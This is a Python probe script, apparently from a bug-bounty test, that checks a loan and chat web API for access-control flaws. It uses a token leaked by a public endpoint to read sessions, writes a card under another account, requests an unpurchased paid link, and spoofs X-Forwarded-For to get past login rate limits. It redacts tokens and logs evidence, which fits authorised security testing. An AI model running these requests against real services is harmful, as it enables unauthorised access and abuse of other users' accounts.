import json, sys, time, random, string
sys.path.insert(0, "../phase4")
import bbr_client as c
T = open("token_p10.txt", encoding="utf-8").read().strip()
out = []
def rnd(n=6): return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))
def rec(tag, method, path, token=False, body=None, headers=None, note=None):
    r = c.send(method, path, token=(T if token else None), json_body=body, timeout=25, headers=headers)
    j = c.jbody(r) if r.get("body") else None
    # redact tokens
    def red(o):
        if isinstance(o, dict):
            return {k: ("<redacted:%d>" % len(v) if k in ("token", "jwt") and isinstance(v, str) else red(v)) for k, v in o.items()}
        if isinstance(o, list): return [red(x) for x in o]
        return o
    rl = {k: v for k, v in (r.get("headers") or {}).items() if k.lower().startswith("ratelimit") or k.lower() == "retry-after"}
    print(f"{tag:28s} {r.get('status')} rl={rl} {json.dumps(red(j), ensure_ascii=False)[:240]}", flush=True)
    out.append({"tag": tag, "method": method, "path": path, "status": r.get("status"), "body": red(j), "rl": rl})
    time.sleep(1.35)
    return j

# 1) anonymous public loan-officer token disclosure for active products
for pid in (114, 79, 94, 54):
    j = rec(f"pub_by_product_{pid}", "GET", f"/api/loan-officer/public/by-product?productId={pid}")
    d = (j or {}).get("data") or {}
    if isinstance(d, dict) and d.get("token"):
        tok = d["token"]
        rec(f"pub_token_sessions_{pid}", "GET", "/api/loan-officer/sessions?token=" + tok)
        break

# 2) anon access to id endpoint (no token)
rec("lo_id12_anon", "GET", "/api/loan-officer?id=12")

# 3) cross-account chat card write via body agentAccount
cn = rnd(6)
j = rec("card_create_cross", "POST", "/api/chat/cards", token=True, body={"agentAccount": "kftzc", "title": cn, "link": "https://example.com/", "btnText": "v"})
cd = (j or {}).get("data") or {}
if (j or {}).get("code") == 0 and cd.get("id"):
    cid = cd["id"]
    print("   created card id:", cid, flush=True)
    rec(f"card_delete_{cid}", "DELETE", f"/api/chat/cards/{cid}", token=True)

# 4) api-links apply for unpurchased paid link 1826
rec("links_apply_1826", "POST", "/api/user/api-links/apply/1826", token=True)

# 5) login rate-limit XFF check (invalid account)
rec("login_bad_no_xff", "POST", "/api/auth/login", body={"account": "zz_nouser_probe1", "password": "x", "deviceInfo": "Mozilla/5.0"})
rec("login_bad_xff_a", "POST", "/api/auth/login", body={"account": "zz_nouser_probe1", "password": "x", "deviceInfo": "Mozilla/5.0"}, headers={"X-Forwarded-For": "203.0.113.7"})
rec("login_bad_xff_b", "POST", "/api/auth/login", body={"account": "zz_nouser_probe1", "password": "x", "deviceInfo": "Mozilla/5.0"}, headers={"X-Forwarded-For": "198.51.100.9"})

json.dump(out, open("evidence/p10_more.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
